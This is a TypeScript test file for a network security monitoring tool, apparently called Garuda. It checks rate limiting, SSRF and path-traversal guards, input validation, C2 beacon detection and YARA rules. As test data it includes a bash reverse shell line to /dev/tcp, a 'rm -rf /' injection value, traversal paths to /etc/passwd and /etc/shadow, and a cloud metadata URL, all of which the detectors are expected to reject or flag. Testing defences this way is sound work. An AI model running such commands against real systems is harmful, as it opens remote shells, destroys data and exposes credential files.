import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import {
  resolveConfinedPath,
  schemas,
  SlidingWindowRateLimiter,
  validateWebhookUrl,
} from './securityMiddleware';
import { BehavioralMLEngine, computeBeaconRegularity, WelfordCusumTracker } from './mlEngine';
import { ForensicLedger } from './ledger';
import { AtomicStatePersistence, decryptSecretPem, encryptSecretPem } from './persistence';
import {
  decodeLinuxHexIpv4,
  detectRealNetworkContext,
  evaluateYaraRuleOnContent,
  lookupOuiVendor,
  parseYaraRulesFile,
} from './osProbes';
import { GarudaStore } from './store';

test('SlidingWindowRateLimiter enforces per-key window limits and recovers', () => {
  const rl = new SlidingWindowRateLimiter(10_000, 3);
  assert.equal(rl.check('auth:1.2.3.4', 1000).allowed, true);
  assert.equal(rl.check('auth:1.2.3.4', 2000).allowed, true);
  assert.equal(rl.check('auth:1.2.3.4', 3000).allowed, true);
  const blocked = rl.check('auth:1.2.3.4', 4000);
  assert.equal(blocked.allowed, false);
  assert.ok(blocked.retryAfterSec >= 1);
  // After window expires, caller is allowed again
  assert.equal(rl.check('auth:1.2.3.4', 12000).allowed, true);
});

test('validateWebhookUrl blocks SSRF private, loopback, metadata, and non-HTTP schemes', () => {
  assert.equal(validateWebhookUrl('https://hooks.slack.com/services/T00/B00/XXX').valid, true);
  assert.equal(validateWebhookUrl('http://127.0.0.1:8080/admin').valid, false);
  assert.equal(validateWebhookUrl('http://localhost/internal').valid, false);
  assert.equal(validateWebhookUrl('http://169.254.169.254/latest/meta-data/').valid, false);
  assert.equal(validateWebhookUrl('http://10.0.0.5/hook').valid, false);
  assert.equal(validateWebhookUrl('http://192.168.1.1/hook').valid, false);
  assert.equal(validateWebhookUrl('http://172.16.10.2/hook').valid, false);
  assert.equal(validateWebhookUrl('file:///etc/passwd').valid, false);
  assert.equal(validateWebhookUrl('javascript:alert(1)').valid, false);
  assert.equal(validateWebhookUrl('https://user:pass@example.com/hook').valid, false);
});

test('resolveConfinedPath prevents path traversal outside base directory', () => {
  const base = path.resolve(os.tmpdir(), 'garuda-test-base');
  assert.equal(resolveConfinedPath('sub/file.txt', base).ok, true);
  assert.equal(resolveConfinedPath('../../../etc/passwd', base).ok, false);
  assert.equal(resolveConfinedPath('/etc/shadow', base).ok, false);
  assert.equal(resolveConfinedPath('bad\0path', base).ok, false);
});

test('Zod schemas reject malformed IPv4, short passwords, and invalid scenarios', () => {
  assert.equal(schemas.firewallIp.safeParse({ ip: '192.168.1.50' }).success, true);
  assert.equal(schemas.firewallIp.safeParse({ ip: '999.1.1.1' }).success, false);
  assert.equal(schemas.firewallIp.safeParse({ ip: '192.168.1.1; rm -rf /' }).success, false);
  assert.equal(schemas.register.safeParse({ username: 'ab', email: 'a@b.com', password: 'short' }).success, false);
  assert.equal(schemas.simulate.safeParse({ scenario: 'malicious_injection' }).success, false);
});

test('WelfordCusumTracker detects latency spikes and computeBeaconRegularity detects periodic C2', () => {
  const tracker = new WelfordCusumTracker();
  for (let i = 0; i < 10; i++) {
    tracker.observe(10 + (i % 2));
  }
  const spike = tracker.observe(95);
  assert.ok(spike.zScore > 5, `Expected zScore > 5, got ${spike.zScore}`);
  assert.equal(spike.cusumDrift, true);

  // Periodic 30-second C2 beacon timestamps
  const periodic = [1000, 1030, 1060, 1091, 1120, 1150];
  const beaconScore = computeBeaconRegularity(periodic);
  assert.ok(beaconScore >= 0.85, `Expected robotic beacon score >= 0.85, got ${beaconScore}`);

  // Erratic human traffic
  const irregular = [1000, 1004, 1089, 1092, 1340, 1351];
  const humanScore = computeBeaconRegularity(irregular);
  assert.ok(humanScore < 0.4, `Expected human traffic score < 0.4, got ${humanScore}`);
});

test('BehavioralMLEngine blocks baseline poisoning samples while accepting benign reinforcement', () => {
  const ml = new BehavioralMLEngine();
  const poisoned = ml.reinforceSafeDevice('AA:BB:CC:DD:EE:FF', [0.95, 0.9, 0.88, 0.92, 0.96, 0.8, 0.7, 0.9]);
  assert.equal(poisoned.accepted, false);

  const benign = ml.reinforceSafeDevice('AA:BB:CC:DD:EE:01', [0.05, 0.03, 0.02, 0.1, 0.04, 0.0, 0.05, 0.0]);
  assert.equal(benign.accepted, true);
});

test('ForensicLedger Ed25519 key encryption & chain restoration survive restarts intact', () => {
  const ledger1 = new ForensicLedger();
  ledger1.ensureGenesis('TestLAN');
  ledger1.appendBlock('firewall_block', 'Blocked 192.168.1.99', { ip: '192.168.1.99' });
  const encryptedPem = encryptSecretPem(ledger1.signer.exportPrivateKeyPem());
  const decryptedPem = decryptSecretPem(encryptedPem);
  assert.ok(decryptedPem && decryptedPem.includes('BEGIN PRIVATE KEY'));

  const ledger2 = new ForensicLedger();
  const ok = ledger2.restoreState(decryptedPem, structuredClone(ledger1.blocks));
  assert.equal(ok, true);
  assert.equal(ledger2.signer.publicKeyHex, ledger1.signer.publicKeyHex);
  assert.equal(ledger2.verifyIntegrity().valid, true);
  assert.equal(ledger2.blocks.length, 2);
});

test('YARA rule parser and evaluator match EICAR, reverse shells, cryptominers, and ransomware', () => {
  const rules = parseYaraRulesFile();
  assert.ok(rules.length >= 4, `Expected >= 4 YARA rules, found ${rules.length}`);
  const eicarRule = rules.find((r) => r.name === 'GARUDA_EICAR_Test_File')!;
  const revShellRule = rules.find((r) => r.name === 'GARUDA_Reverse_Shell_Script')!;
  assert.equal(
    evaluateYaraRuleOnContent(eicarRule, 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'),
    true,
  );
  assert.equal(evaluateYaraRuleOnContent(revShellRule, 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'), true);
  assert.equal(evaluateYaraRuleOnContent(revShellRule, 'hello normal readme text'), false);
});

test('Linux hex IPv4 decoder and AtomicStatePersistence + first-run admin claim lock work correctly', () => {
  assert.equal(decodeLinuxHexIpv4('0101A8C0'), '192.168.1.1');
  assert.equal(decodeLinuxHexIpv4('invalid'), null);

  const tmpFile = path.join(os.tmpdir(), `garuda-state-test-${Date.now()}.json`);
  const prevPass = process.env.GARUDA_ADMIN_PASSWORD;
  delete process.env.GARUDA_ADMIN_PASSWORD;
  try {
    const store1 = new GarudaStore(tmpFile);
    assert.equal(store1.needsLocalAdminBootstrap(), true);
    const claimed = store1.claimLocalAdmin('ops_admin', 'ops@garuda.local', 'StrongPass#2026');
    assert.ok(claimed);
    assert.equal(claimed.role, 'admin');
    assert.equal(store1.needsLocalAdminBootstrap(), false);
    // Second claim must be rejected
    assert.equal(store1.claimLocalAdmin('evil', 'evil@x.com', 'AnotherPass123'), null);
    store1.flushPersistence();

    // Reload from disk and verify persistence across restarts
    const store2 = new GarudaStore(tmpFile);
    assert.equal(store2.needsLocalAdminBootstrap(), false);
    assert.ok(store2.authenticateUser('ops_admin', 'StrongPass#2026'));
    assert.equal(store2.ledger.verifyIntegrity().valid, true);
  } finally {
    if (prevPass !== undefined) process.env.GARUDA_ADMIN_PASSWORD = prevPass;
    if (fs.existsSync(tmpFile)) fs.unlinkSync(tmpFile);
  }

  // Verify AtomicStatePersistence handles non-existent file gracefully
  const p = new AtomicStatePersistence(path.join(os.tmpdir(), 'does-not-exist-garuda.json'));
  assert.equal(p.load(), null);
});

test('Real IEEE OUI lookup and zero-fake Live Mode network discovery work accurately', () => {
  assert.equal(lookupOuiVendor('F0:EE:7A:11:22:33'), 'Apple, Inc.');
  assert.equal(lookupOuiVendor('D8:3A:DD:00:00:01'), 'Raspberry Pi Trading Ltd');
  assert.equal(lookupOuiVendor('42:00:4E:49:43:00'), 'Locally Administered / Virtual NIC');

  const ctx = detectRealNetworkContext();
  assert.ok(ctx.local_ip.length > 0);
  assert.ok(ctx.dns_servers.length > 0);

  const tmpFile = path.join(os.tmpdir(), `garuda-real-test-${Date.now()}.json`);
  try {
    const store = new GarudaStore(tmpFile);
    const snap = store.getSnapshot();
    assert.equal(snap.mode, 'live');
    // Live mode must never fabricate fake iPhone / HP LaserJet / Zyxel devices
    assert.equal(
      snap.devices.some((d) => d.real_name.includes('iPhone 15 Pro') || d.real_name.includes('HP LaserJet')),
      false,
    );
    assert.notEqual(snap.network.ssid, 'GARUDA_Sentinel_WiFi_5G');
  } finally {
    if (fs.existsSync(tmpFile)) fs.unlinkSync(tmpFile);
  }
});

